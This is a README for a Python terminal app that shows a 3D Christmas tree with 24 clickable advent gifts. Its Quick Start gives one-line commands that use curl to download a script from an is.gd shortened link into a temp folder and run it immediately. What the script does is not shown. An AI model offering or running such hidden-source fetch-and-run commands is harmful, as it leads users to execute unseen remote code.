<div align="center">

# 🎄 3D Terminal Advent Calendar 2026

**An interactive, real-time 3D Christmas tree rendered directly inside your terminal — featuring falling snow, twinkling lights, and 24 clickable advent gifts.**

![Python](https://img.shields.io/badge/Python-3.8%2B-3776AB?style=flat-square&logo=python&logoColor=white)
![Platform](https://img.shields.io/badge/Platform-Windows%2010%20%7C%20Windows%2011%20%7C%20macOS-lightgrey?style=flat-square)
![Edition](https://img.shields.io/badge/Edition-December%202026-c0392b?style=flat-square)

</div>

---

## ✨ Features

* **🌲 Real-Time 3D Engine:** Bottom-to-top build animation with 28,000+ 3D vectors, dynamic lighting, ornaments, and falling snow.
* **🎁 24 Interactive Gifts:** Click directly on the numbered gift boxes (`01`–`24`) beneath the tree to unlock daily surprises.
* **📅 Real-Time Date Lock:** Doors automatically unlock on their matching December date — no peeking ahead.
* **🖥️ Dual Render Modes:** Switch seamlessly between classic ASCII art and high-density subpixel rendering (`H`).
* **💾 Persistent Progress:** Opened doors are automatically saved locally so your calendar stays up to date.

---

## 🚀 Quick Start

> **Prerequisites:** **Python 3** must be installed on your system. Missing dependencies (`numpy`) are installed automatically on the first launch.

### 🪟 Windows 11 (CMD / Windows Terminal)
```cmd
curl -fL is.gd/advent26_win11 -o %temp%\a.py&&python %temp%\a.py
```

### 🪟 Windows 10 (CMD)
```cmd
curl -fL is.gd/advent26_win10 -o %temp%\a.py&&(py %temp%\a.py||python %temp%\a.py)
```

### 🍎 macOS (Terminal)
```bash
curl -fL is.gd/advent26_mac -o /tmp/a.py&&python3 /tmp/a.py
```

---

## 🎮 Controls

| Key / Input | Action |
| :--- | :--- |
| **🖱️ Left Click** on `01`–`24` | Open a gift box *(or type the 2-digit number)* |
| **`Esc`** / **`Enter`** / **Click** | Close an open gift popup |
| **`H`** | Toggle between **ASCII** and **HD** render mode |
| **`Space`** | Pause / resume tree rotation |
| **`+`** / **`-`** | Zoom camera in / out |
| **`Q`** or **`Ctrl + C`** | Exit application |

---

## ⚙️ Technical Notes

* **Platform-Specific Builds:** Uses dedicated scripts (`win11.py`, `win10.py`, `mac.py`) to ensure full compatibility with 24-bit TrueColor, legacy Windows console VT sequences, macOS 256-color ANSI output, and mouse tracking.
* **Save Location:** Calendar progress is stored in `~/.advent_2026_opened.json`.
* **💡 Pro Tip:** Zoom out your terminal font (`Ctrl` + `-` on Windows or `Cmd` + `-` on macOS) for significantly higher visual detail.
